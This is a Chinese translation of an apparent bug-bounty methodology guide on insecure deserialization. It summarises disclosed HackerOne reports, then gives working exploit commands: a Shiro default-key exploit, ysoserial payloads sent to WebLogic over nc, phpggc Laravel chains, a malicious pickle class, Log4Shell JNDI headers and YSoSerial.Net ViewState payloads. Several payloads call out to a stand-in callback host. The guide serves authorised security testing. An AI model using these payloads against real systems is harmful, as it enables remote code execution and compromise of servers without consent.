> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-deserialization.md](../../disclosed-reports/hunt-deserialization.md)

# 已公开披露报告 — 不安全反序列化

基于公开漏洞赏金报告构建的模式库。下方**引用的 20 篇**是可点击且经内容核验的；其余模式来自公开披露的操作者知识。根据本目录 README 的约定，本技能的 `report_count` 已与实际引用数量（20）核对一致。

---

## 引用的公开示例

### PHP 对象注入与 Phar 反序列化

- **来源：** 某 WordPress 主机上的 CSV 导入器触达了 Phar 反序列化注入点，使已认证用户获得代码执行（<https://hackerone.com/reports/403083>）；Concrete5 8.5.4 将攻击者输入传入 `is_dir()`，因此构造的 `phar://` 路径触发了对象注入和任意文件删除（<https://hackerone.com/reports/921288>）；一个 PHP 应用中的类型混淆缺陷升级为对象注入，进而升级为 SQL 注入（<https://hackerone.com/reports/202774>）；MyBB 的 GMP 反序列化让构造的 `__wakeup()` 可以更新任意对象属性，在 1.8.3 及以下版本实现 RCE（<https://hackerone.com/reports/198734>）。
- **模式形态：** 只要文件系统函数被传入路径——`is_dir`、`file_exists`、`getimagesize`、`file_get_contents`——PHP 就会进行反序列化。`phar://` 包装器使任何此类调用都成为反序列化注入点，因此上传功能和文件检查其实是同一个缺陷。魔术方法（`__wakeup`、`__destruct`、`__toString`）就是 gadget 面，而 `__wakeup` 内部的属性更新原语正是把没有明显注入点的类变成 RCE 的关键。
- **关键技巧：** 枚举每个接受用户控制路径的函数，而不只是 `unserialize()` 调用。合法的 PHAR 归档必须先存在于磁盘上（上传一张图像），然后以 `phar://./uploads/x.jpg` 引用它。对于直接的对象注入，遍历已加载类寻找 `__destruct`/`__wakeup`，并构建该版本代码允许的属性链。
- **为何重要：** 这些从已认证上传即可换来代码执行或文件删除，而 Phar 变体对任何只 grep `unserialize(` 的扫描器都不可见。

### 暴露中间件上的 Java 反序列化

- **来源：** 某支付子域名上的 JBoss 路径在无校验的情况下反序列化用户提供的 Java 对象，导致 RCE（<https://hackerone.com/reports/221294>）；同一资产中暴露的 `JMXInvokerServlet`/`EJBInvokerServlet` 可用 ysoserial payload 触达，仅被出口过滤挡住（<https://hackerone.com/reports/153026>）；一个 Apache Flex BlazeDS `messagebroker/amf` 端点接受了用于 CVE-2017-5641 的 AMF payload，并用带外回连而非 shell 加以证明（<https://hackerone.com/reports/728614>）；而在一个移动应用中，JSON 包装器可实例化任意 Java 对象，暴露了设备上跨应用的会话数据（<https://hackerone.com/reports/453791>）。
- **模式形态：** 注入点位于中间件而非应用代码：JBoss invoker servlet、BlazeDS AMF、WebLogic T3/IIOP、Spring HTTP invoker。应用从未写过 `ObjectInputStream` 调用，因此代码审查什么也发现不了，只有暴露的路径本身会暴露问题。
- **关键技巧：** 通过响应头、错误页面和默认路径（`/invoker/EJBInvokerServlet`、`/*.amf`、`/wls-wsat/`）对中间件进行指纹识别，然后先发送仅 DNS 的 ysoserial gadget。回连无需 shell 即可证明反序列化，这正是出口被过滤时它仍可报告的原因。
- **为何重要：** 一条未打补丁的中间件路径即可在主机上实现完全 RCE，而带外证明让报告保持干净且非破坏性。

### .NET ViewState 与 cookie 反序列化

- **来源：** 一个 DNN 站点在任何 404 页面上反序列化 `DNNPersonalization` cookie，导致 RCE 和文件读写（<https://hackerone.com/reports/876708>）；DotNetNuke 5.0.0-9.3.0 中的同一 cookie 缺陷是 CVE-2017-9822（<https://hackerone.com/reports/2762119>）；一个 8x8 主机沦陷于 .NET `VSTATE` 反序列化（<https://hackerone.com/reports/1391576>）；两个不同项目都就 Telerik Web UI 支付了赏金，其中 CVE-2017-11317（任意文件上传）与 CVE-2019-18935（反序列化）串联实现 RCE（<https://hackerone.com/reports/838196>, <https://hackerone.com/reports/1174185>）。
- **模式形态：** ASP.NET 将状态序列化到客户端持有的内容中——`__VIEWSTATE`、个性化 cookie、`VSTATE` 数据块——服务器再将其反序列化回来。机器密钥或签名密钥泄露会把这一点变成任意对象原语。Telerik 的 `Telerik.Web.UI.WebResource.axd?type=rau` 是反复出现的第三方案例。
- **关键技巧：** 在错误页面上也要寻找状态参数，而不只是在渲染它的页面上，然后检查该值是否签名以及密钥是否泄露（machine-key 片段泄露、仓库中的硬编码密钥，或 Telerik 上传处理程序）。一个只能带来文件读取的反序列化 cookie 仍然值得报告。
- **为何重要：** 未认证的 404 页面变成了 RCE，而 Telerik 利用链是 H1 上最常见的高额赏金 RCE 形态之一。

### 经由第二个缺陷触达的反序列化

- **来源：** 某 WordPress 插件中的未认证 SQL 注入串联到插件自身的不安全反序列化，导致 RCE（<https://hackerone.com/reports/1842674>）；Liberapay 中的 SQL 注入之所以升级为 RCE，仅因为之后触达了一个不安全反序列化注入点（<https://hackerone.com/reports/361341>）；在 8x8 的 Automation Builder 中，服务端模板求值将 Newtonsoft JSON 对象交给 Jint JavaScript 引擎，因此构造的 JSON 响应迫使引擎执行任意调用（<https://hackerone.com/reports/3861550>, $3,000）；一个可由管理员安装的 ownCloud 应用（OwnBackup）将不可信数据反序列化为 RCE（<https://hackerone.com/reports/562335>）。
- **模式形态：** 反序列化注入点并非入口。第一个缺陷（SQLi、由 SSRF 提供的 JSON 响应、模板引擎）让攻击者放置或塑造第二个组件要反序列化的数据，而获赏的是整条利用链。
- **关键技巧：** 当 SQL 注入或模板注入报告仅被评为 medium 时，追问接下来有什么在消费这些数据——缓存、队列、由任务读取的 JSON 列、求值对象的 JS 引擎。将整条链写成一份报告；项目为利用链付赏，而不是为各部分。
- **为何重要：** 这就是“medium”注入变成 critical 的方式，也是现代应用代码中反序列化最常见的出现方式——在那里没人直接调用 `unserialize`。

### 库层面的不安全反序列化

- **来源：** Apache Airflow 2.8.1 之前允许攻击者绕过 `enable_xcom_pickling` 保护污染 XCom 数据，导致 pickle 反序列化（CVE-2023-50943, <https://hackerone.com/reports/2334460>）；Kredis 将不可信 JSON 反序列化为任意类（CVE-2023-27531, <https://hackerone.com/reports/2071554>）；而 Rails 的 Kredis 使用了 `JSON.load`，因此从类型转换即可实例化意外类（<https://hackerone.com/reports/1702859>）。
- **模式形态：** 缺陷存在于依赖项的默认行为中：`JSON.load` 对比 `JSON.parse`、默认使用 pickle 序列化器、一个默认关闭但可被较低权限用户设置的配置标志。应用代码看起来正确，而不安全的行为由库执行。
- **关键技巧：** 在依赖树中搜索不安全反序列化原语（`pickle.loads`、`JSON.load`、`Marshal.load`、未使用 `SafeLoader` 的 `yaml.load`、`ObjectInputStream`），然后找到触达它们的输入路径。对公告做版本 diff，以了解哪个版本修复了它。
- **为何重要：** 这些单独看通常严重性较低，但它们是让无关数据写入缺陷可被利用的 gadget，而且确认成本很低。

## 模式 1：Apache Shiro RememberMe → RCE（Critical，$15,000）

**技术栈：** Apache Shiro 1.2.4，默认 AES 密钥 `kPH+bIxk5D2deZiIxcaaaA==`

**检测：**

```bash
curl -sI https://target.com/ | grep -i "rememberMe"
# Set-Cookie: rememberMe=deleteMe → Shiro confirmed
```

**利用：**

```bash
python3 shiro_exploit.py -u https://target.com/ \
  -k "kPH+bIxk5D2deZiIxcaaaA==" \
  -c "curl http://COLLAB_HOST/shiro-rce"
```

**根本原因：** 默认 AES-128-CBC 密钥 + 通过 CommonsCollections gadget 对 rememberMe cookie 值进行 Java 反序列化。

**影响：** 以应用用户身份实现完全 RCE。

---

## 模式 2：Oracle WebLogic T3 反序列化（Critical，$20,000）

**技术栈：** WebLogic 10.3.6，端口 7001 T3 协议
**CVE：** CVE-2019-2725, CVE-2020-14882

**检测：**

```bash
nmap -sV -p 7001 target.com
# Service: weblogic
curl -s http://target.com:7001/wls-wsat/CoordinatorPortType
```

**利用：**

```bash
java -jar ysoserial-all.jar CommonsCollections1 \
  'curl http://COLLAB_HOST/weblogic-rce' | nc target.com 7001
```

**影响：** 以 WebLogic 服务账户身份执行操作系统命令。

---

## 模式 3：通过 Laravel Cookie 的 PHP 对象注入（High，$4,000）

**技术栈：** PHP 7.x + Laravel（session 驱动中的 unserialize）

**检测：**

```bash
# Laravel session cookie — base64 decode reveals serialized PHP
echo "COOKIE_VALUE" | base64 -d | xxd | head
# Look for: O:8: pattern = PHP serialized object
```

**通过 phpggc 利用：**

```bash
php phpggc Laravel/RCE5 system 'id > /tmp/rce-proof' | base64
# Set as session cookie, send request
```

**可用 gadget 链：** Laravel/RCE1-9, Symfony/RCE1-7, WordPress/RCE1

---

## 模式 4：通过 ML 模型上传的 Python Pickle RCE（Critical，$12,000）

**端点：** `POST /api/model/load`，接受 `.pkl` 文件

**payload：**

```python
import pickle, os, base64

class Exploit:
    def __reduce__(self):
        return (os.system, ('curl http://COLLAB_HOST/pickle-rce',))

payload = base64.b64encode(pickle.dumps(Exploit()))
# Upload as model.pkl
```

**影响：** 以 Python Web 服务器进程身份实现 RCE。

---

## 模式 5：Log4Shell CVE-2021-44228（Critical，$0 — 已修补，但仍可在内部测试）

**检测：**

```bash
# Test all user-controlled inputs
curl -H 'User-Agent: ${jndi:dns://COLLAB_HOST/ua}' https://target.com/
curl -H 'X-Forwarded-For: ${jndi:dns://COLLAB_HOST/xff}' https://target.com/
```

**利用链：** JNDI 查找 → 攻击者 LDAP → 加载恶意 Java 类 → RCE

**仍然相关：** 内部/遗留系统、运行旧 JDK 的自托管企业应用。

---

## 模式 6：未做 MAC 校验的 .NET ViewState（High，$3,500）

**技术栈：** ASP.NET WebForms，`EnableViewStateMac=false` 或 machineKey 暴露

**检测：**

```bash
# Look in page source for __VIEWSTATE without __VIEWSTATEMAC
curl -s https://target.com/Default.aspx | grep -i "viewstate"
```

**通过 YSoSerial.Net 利用：**

```bash
dotnet YSoSerial.exe -f BinaryFormatter \
  -g TypeConfuseDelegate \
  -c "cmd /c curl http://COLLAB_HOST/viewstate-rce" \
  -o base64
# Submit as __VIEWSTATE parameter value
```

---

## 模式 7：Ruby on Rails Marshal.load（Critical，$8,000）

**技术栈：** Rails < 3.2.x（签名 cookie 中的遗留会话存储）
**CVE：** CVE-2013-0156 — 影响仍在运行的旧应用

**检测：** 名为 `_session_id` 的 cookie，带有 Marshal.dump payload 格式

**Gadget：** Gem::Requirement gadget 链 → 通过 `Gem.source_index` 实现代码执行

---

## 工具参考

```bash
# ysoserial (Java)
java -jar ysoserial-all.jar CommonsCollections6 'id' | base64 -w0

# phpggc (PHP)
php phpggc -l              # list all available gadget chains
php phpggc Laravel/RCE5 system id

# YSoSerial.Net (.NET)
dotnet YSoSerial.exe -h    # list gadgets

# OOB detection
interactsh-client -v -n 5  # start listener first

# JNDI exploit kit for Log4Shell
git clone https://github.com/pimps/JNDI-Exploit-Kit
```
